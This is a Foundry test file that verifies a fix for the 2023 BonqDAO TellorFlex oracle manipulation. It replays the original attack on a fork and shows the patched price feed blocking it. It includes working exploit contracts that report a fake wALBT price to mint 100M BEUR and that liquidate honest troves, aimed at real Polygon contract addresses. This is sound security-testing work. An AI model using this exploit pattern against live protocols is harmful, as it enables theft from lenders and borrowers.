// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.17;

import "forge-std/Test.sol";

// Patch verification for the BonqDAO (Feb 2023) TellorFlex price manipulation.
//
// The fix (patch/fix.diff): TellorPriceFeed.price() reads
// getDataBefore(queryId, block.timestamp - 15 minutes) instead of getCurrentValue(queryId),
// so a value is only used once it has been on chain for the dispute window. The patched
// runtime in patch/runtime/<address>.hex is the patched source (patch/src/...) compiled with
// the on-chain contract's exact compiler settings, immutables carried over; it is built by
// crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM Playground runs
// in "Patched" mode.
//
// The offline fork snapshot (anvil_state.json) only holds the storage the original PoC
// touched, and the original PoC only ever read the newest wALBT/USD report. The feed's older
// reports are not in it. _seedRealReports() writes back the last ten reports exactly as they
// were on Polygon at block 38,792,977 (read with eth_call / eth_getStorageAt), so the patched
// getDataBefore() lookup sees the same history it saw on-chain.
//
// Run offline: _shared/run_poc.sh 2023-02-BonqDAO_exp --match-path test/BonqDAO_patch.sol -vv

interface IBonqTellorFlex {
    function getStakeAmount() external view returns (uint256);
    function depositStake(uint256 _amount) external;
    function submitValue(bytes32 _queryId, bytes memory _value, uint256 _nonce, bytes memory _queryData) external;
    function getNewValueCountbyQueryId(bytes32 _queryId) external view returns (uint256);
    function getCurrentValue(bytes32 _queryId) external view returns (bytes memory);
}

interface IBonqTroveFactory {
    function createTrove(address _token) external returns (address trove);
    function firstTrove(address _token) external view returns (address);
    function nextTrove(address _token, address _trove) external view returns (address);
}

interface IBonqTrove {
    function increaseCollateral(uint256 _amount, address _newNextTrove) external;
    function borrow(address _recipient, uint256 _amount, address _newNextTrove) external;
    function liquidate() external;
    function debt() external view returns (uint256);
    function collateral() external view returns (uint256);
}

interface IBonqPriceFeed {
    function price() external view returns (uint256);
}

interface IBonqERC20 {
    function balanceOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
}

IBonqTellorFlex constant TELLOR_FLEX = IBonqTellorFlex(0x8f55D884CAD66B79e1a131f6bCB0e66f4fD84d5B);
IBonqTroveFactory constant TROVE_FACTORY = IBonqTroveFactory(0x3bB7fFD08f46620beA3a9Ae7F096cF2b213768B3);
IBonqERC20 constant TRB = IBonqERC20(0xE3322702BEdaaEd36CdDAb233360B939775ae5f1);
IBonqERC20 constant WALBT = IBonqERC20(0x35b2ECE5B1eD6a7a99b83508F8ceEAB8661E0632);
IBonqERC20 constant BEUR = IBonqERC20(0x338Eb4d394a4327E5dB80d08628fa56EA2FD4B81);
address constant TELLOR_PRICE_FEED = 0xa1620Af6138D2754F7250299DC9024563bd1a5D6; // the patched contract
bytes32 constant WALBT_QUERY_ID = 0x12906c5e9178631dba86f1f750f7ab7451c61e6357160eb890029b9eac1fb235;
// SpotPrice("albt", "usd") — keccak256 of this is WALBT_QUERY_ID
bytes constant WALBT_QUERY_DATA =
    hex"00000000000000000000000000000000000000000000000000000000000000400000000000000000000000000000000000000000000000000000000000000080000000000000000000000000000000000000000000000000000000000000000953706f745072696365000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000c0000000000000000000000000000000000000000000000000000000000000004000000000000000000000000000000000000000000000000000000000000000800000000000000000000000000000000000000000000000000000000000000004616c62740000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000000037573640000000000000000000000000000000000000000000000000000000000";

/// Attack Tx1 from test/BonqDAO_exp.sol (Exploit.tx1_mintMassiveAmountOfBEUR, the same calls as
/// the Playground's BonqDrain.run()), without the forge-std dependency so it can run against
/// both versions.
contract BonqTx1Exploit {
    address public maliciousTrove;
    address public maliciousTrove2;

    function run() external {
        BonqReporter reporter = new BonqReporter();
        TRB.transfer(address(reporter), TELLOR_FLEX.getStakeAmount()); // 10 TRB stake
        reporter.updatePrice(10e18, 5e27); // wALBT/USD = 5,000,000,000

        maliciousTrove = TROVE_FACTORY.createTrove(address(WALBT));
        WALBT.transfer(maliciousTrove, 0.1 * 1e18); // 0.1 wALBT collateral
        IBonqTrove(maliciousTrove).increaseCollateral(0, address(0));
        IBonqTrove(maliciousTrove).borrow(address(this), 100_000_000e18, address(0)); // 100M BEUR

        maliciousTrove2 = TROVE_FACTORY.createTrove(address(WALBT));
        WALBT.transfer(maliciousTrove2, WALBT.balanceOf(address(this)));
        IBonqTrove(maliciousTrove2).increaseCollateral(0, address(0));
    }

    /// Called by BonqReporter via delegatecall: stake 10 TRB and report _price for wALBT/USD.
    function updatePrice(uint256 _stake, uint256 _price) external {
        TRB.approve(address(TELLOR_FLEX), type(uint256).max);
        TELLOR_FLEX.depositStake(_stake);
        TELLOR_FLEX.submitValue(WALBT_QUERY_ID, abi.encodePacked(_price), 0, WALBT_QUERY_DATA);
    }
}

/// The PoC's PriceReporter: a fresh staker that reports via delegatecall into its caller.
contract BonqReporter {
    function updatePrice(uint256 _stake, uint256 _price) external {
        (bool suc,) = msg.sender.delegatecall(abi.encodeWithSignature("updatePrice(uint256,uint256)", _stake, _price));
        require(suc, "Update price failed");
    }
}

contract BonqDAOPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xa1620af6138d2754f7250299dc9024563bd1a5d6.hex";
    uint256 constant FORK_BLOCK = 38_792_977; // same block as test/BonqDAO_exp.sol
    uint256 constant TELLOR_REPORTS_SLOT = 18; // TellorFlex: mapping(bytes32 => Report) reports

    // The last ten wALBT/USD reports on Polygon at block 38,792,977 (index, timestamp, value).
    uint256 constant FIRST_SEEDED_INDEX = 1667;
    uint256 constant LATEST_INDEX = 1676; // getNewValueCountbyQueryId() == 1677
    uint256 constant LATEST_TS = 1_675_275_462; // 694 s before the fork block: too fresh for the patch
    uint256 constant LATEST_PRICE = 106_663_557_003_658_926; // 0.10666 USD per wALBT
    uint256 constant SETTLED_TS = 1_675_271_468; // the newest report older than 15 minutes
    uint256 constant SETTLED_PRICE = 107_241_688_387_745_976; // 0.10724 USD per wALBT

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8549", FORK_BLOCK);
        vm.label(address(TELLOR_FLEX), "TellorFlex");
        vm.label(TELLOR_PRICE_FEED, "TellorPriceFeed");
        _seedRealReports();
        _skipOccupiedCloneAddresses();
    }

    /// The snapshot also holds code at the trove factory's next CREATE addresses (troves the
    /// original PoC run cloned), so createTrove() would fail with "ERC1167: create failed".
    /// Advance the factory's nonce past them; nothing else about the factory changes.
    function _skipOccupiedCloneAddresses() internal {
        address factory = address(TROVE_FACTORY);
        uint64 n = vm.getNonce(factory);
        uint64 start = n;
        while (vm.computeCreateAddress(factory, n).code.length > 0) n++;
        if (n != start) vm.setNonce(factory, n);
        emit log_named_uint("trove factory nonce advanced past occupied clone addresses", n - start);
    }

    function _applyPatch() internal {
        vm.etch(TELLOR_PRICE_FEED, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _seedRealReports() internal {
        uint256[10] memory ts = [
            uint256(1_675_242_593), 1_675_246_200, 1_675_249_808, 1_675_253_420, 1_675_257_029,
            1_675_260_635, 1_675_264_243, 1_675_267_853, SETTLED_TS, LATEST_TS
        ];
        uint256[10] memory val = [
            uint256(108_348_042_425_641_847), 108_100_000_000_000_002, 108_524_488_512_644_041,
            109_123_075_372_917_183, 109_469_999_999_999_998, 108_860_212_357_326_902,
            108_426_999_999_999_996, 108_190_999_999_999_996, SETTLED_PRICE, LATEST_PRICE
        ];
        bytes32 base = keccak256(abi.encode(WALBT_QUERY_ID, TELLOR_REPORTS_SLOT)); // Report struct
        require(uint256(vm.load(address(TELLOR_FLEX), base)) == LATEST_INDEX + 1, "timestamps.length");
        uint256 arrayStart = uint256(keccak256(abi.encode(base)));
        for (uint256 i = 0; i < ts.length; i++) {
            vm.store(address(TELLOR_FLEX), bytes32(arrayStart + FIRST_SEEDED_INDEX + i), bytes32(ts[i]));
            // valueByTimestamp[ts] (Report slot + 3): a 32-byte `bytes` value -> long encoding
            bytes32 valueSlot = keccak256(abi.encode(ts[i], uint256(base) + 3));
            vm.store(address(TELLOR_FLEX), valueSlot, bytes32(uint256(32 * 2 + 1)));
            vm.store(address(TELLOR_FLEX), keccak256(abi.encode(valueSlot)), bytes32(val[i]));
        }
        // Same view of the feed as on-chain: the newest report is LATEST_PRICE.
        require(uint256(bytes32(TELLOR_FLEX.getCurrentValue(WALBT_QUERY_ID))) == LATEST_PRICE, "seed");
    }

    // The snapshot already has code at this test contract's CREATE addresses (the original
    // PoC deployed its Exploit there), so contracts are deployed with CREATE2.
    uint256 private salt;

    function _newExploit() internal returns (BonqTx1Exploit) {
        return new BonqTx1Exploit{salt: bytes32(++salt)}();
    }

    function _attack() internal returns (BonqTx1Exploit exploit) {
        exploit = _newExploit();
        deal(address(TRB), address(exploit), 10e18);
        deal(address(WALBT), address(exploit), 13.35973256272339977e18);
        exploit.run();
    }

    /// Control: on the original code the 5e9 report is used at once and 100M BEUR are minted.
    function test_vulnerable_mintsHundredMillionBEUR() public {
        uint256 supplyBefore = BEUR.totalSupply();
        BonqTx1Exploit exploit = _attack();
        emit log_named_decimal_uint("vulnerable: wALBT price used", IBonqPriceFeed(TELLOR_PRICE_FEED).price(), 18);
        emit log_named_decimal_uint("vulnerable: BEUR minted to exploit", BEUR.balanceOf(address(exploit)), 18);
        emit log_named_decimal_uint("vulnerable: debt of the 0.1 wALBT trove", IBonqTrove(exploit.maliciousTrove()).debt(), 18);
        assertEq(BEUR.balanceOf(address(exploit)), 100_000_000e18, "100M BEUR minted");
        assertGt(BEUR.totalSupply(), supplyBefore + 100_000_000e18, "supply inflated");
    }

    /// The same attack on the patched feed: the fresh 5e9 report is ignored, the 0.1 wALBT trove
    /// is valued at the settled market price, and the borrow reverts. Nothing is minted.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 supplyBefore = BEUR.totalSupply();

        BonqTx1Exploit exploit = _newExploit();
        deal(address(TRB), address(exploit), 10e18);
        deal(address(WALBT), address(exploit), 13.35973256272339977e18);
        vm.expectRevert(bytes("41670 TCR must be > MCR"));
        exploit.run();

        assertEq(BEUR.balanceOf(address(exploit)), 0, "no BEUR minted to the exploit");
        assertEq(BEUR.totalSupply(), supplyBefore, "BEUR supply unchanged");
        assertEq(WALBT.balanceOf(address(exploit)), 13.35973256272339977e18, "collateral not spent");
        emit log_named_decimal_uint("patched: wALBT price used (USD)", IBonqPriceFeed(TELLOR_PRICE_FEED).price(), 18);
        emit log_named_decimal_uint("patched: BEUR minted to exploit", BEUR.balanceOf(address(exploit)), 18);
        assertEq(IBonqPriceFeed(TELLOR_PRICE_FEED).price(), SETTLED_PRICE, "feed still prices wALBT at the settled report");
    }

    /// Control for the second half of the attack (Tx2): a fresh "crash" report lets anyone
    /// liquidate an honest wALBT trove on the original code.
    function test_vulnerable_crashReportLiquidatesHonestTrove() public {
        address victim = _firstTroveWithDebt();
        _reportFromFreshStaker(0.0000001 * 1e18);
        uint256 collateralBefore = IBonqTrove(victim).collateral();
        IBonqTrove(victim).liquidate();
        emit log_named_decimal_uint("vulnerable: honest trove collateral seized", collateralBefore, 18);
        assertEq(IBonqTrove(victim).collateral(), 0, "victim's collateral seized");
    }

    /// Patched: the crash report is not used, the honest trove stays healthy, liquidate() reverts.
    function test_patched_crashReportCannotLiquidate() public {
        _applyPatch();
        address victim = _firstTroveWithDebt();
        _reportFromFreshStaker(0.0000001 * 1e18);
        uint256 collateralBefore = IBonqTrove(victim).collateral();
        vm.expectRevert(bytes("454f4 CR must lt MCR")); // the trove is healthy at the settled price
        IBonqTrove(victim).liquidate();
        assertEq(IBonqTrove(victim).collateral(), collateralBefore, "victim keeps its collateral");
        emit log_named_decimal_uint("patched: honest trove keeps collateral", collateralBefore, 18);
        assertEq(IBonqPriceFeed(TELLOR_PRICE_FEED).price(), SETTLED_PRICE, "crash report ignored");
    }

    /// Functionality: the patched feed follows honest reports with a 15-minute delay, and an
    /// honest user can still open a trove and borrow against wALBT at that price.
    function test_patched_honestPriceAndBorrowStillWork() public {
        _applyPatch();
        IBonqPriceFeed feed = IBonqPriceFeed(TELLOR_PRICE_FEED);

        // The newest report is 694 s old: not used yet, the previous (settled) one is.
        assertEq(feed.price(), SETTLED_PRICE, "settled report used");
        vm.warp(LATEST_TS + 15 minutes); // getDataBefore() is strict: exactly 15 minutes is not enough
        assertEq(feed.price(), SETTLED_PRICE, "newest report still inside the window");
        vm.warp(LATEST_TS + 15 minutes + 1);
        assertEq(feed.price(), LATEST_PRICE, "newest report used once it is older than 15 minutes");

        // An honest borrower: 100,000 wALBT (~10,700 USD) of collateral, borrow 1,000 BEUR.
        address alice = makeAddr("alice");
        deal(address(WALBT), alice, 100_000e18);
        vm.startPrank(alice);
        address trove = TROVE_FACTORY.createTrove(address(WALBT));
        WALBT.transfer(trove, 100_000e18);
        IBonqTrove(trove).increaseCollateral(0, address(0));
        IBonqTrove(trove).borrow(alice, 1_000e18, address(0));
        vm.stopPrank();
        emit log_named_decimal_uint("patched: honest borrower received BEUR", BEUR.balanceOf(alice), 18);
        emit log_named_decimal_uint("patched: honest trove debt", IBonqTrove(trove).debt(), 18);
        assertEq(BEUR.balanceOf(alice), 1_000e18, "honest borrow works");
    }

    /// Functionality: a value reported now is ignored for 15 minutes (the window in which it can
    /// be disputed), then used like any other report.
    function test_patched_freshReportWaitsForDisputeWindow() public {
        _applyPatch();
        vm.warp(LATEST_TS + 15 minutes + 1); // the latest real report is settled
        uint256 reportedAt = block.timestamp;
        _reportFromFreshStaker(0.2e18);
        assertEq(IBonqPriceFeed(TELLOR_PRICE_FEED).price(), LATEST_PRICE, "fresh report not used yet");
        vm.warp(reportedAt + 15 minutes);
        assertEq(IBonqPriceFeed(TELLOR_PRICE_FEED).price(), LATEST_PRICE, "still inside the dispute window");
        vm.warp(reportedAt + 15 minutes + 1);
        assertEq(IBonqPriceFeed(TELLOR_PRICE_FEED).price(), 0.2e18, "used after the dispute window");
    }

    /// A new staker (the PoC's PriceReporter pattern) stakes 10 TRB and reports `price`.
    function _reportFromFreshStaker(uint256 price) internal {
        BonqTx1Exploit host = _newExploit(); // only its updatePrice() code is used
        BonqReporter r = new BonqReporter{salt: bytes32(++salt)}();
        deal(address(TRB), address(r), 10e18);
        vm.prank(address(host));
        r.updatePrice(10e18, price); // delegatecalls host.updatePrice in r's context
    }

    function _firstTroveWithDebt() internal view returns (address t) {
        t = TROVE_FACTORY.firstTrove(address(WALBT));
        while (t != address(0) && IBonqTrove(t).debt() == 0) {
            t = TROVE_FACTORY.nextTrove(address(WALBT), t);
        }
        require(t != address(0), "no wALBT trove with debt");
    }
}
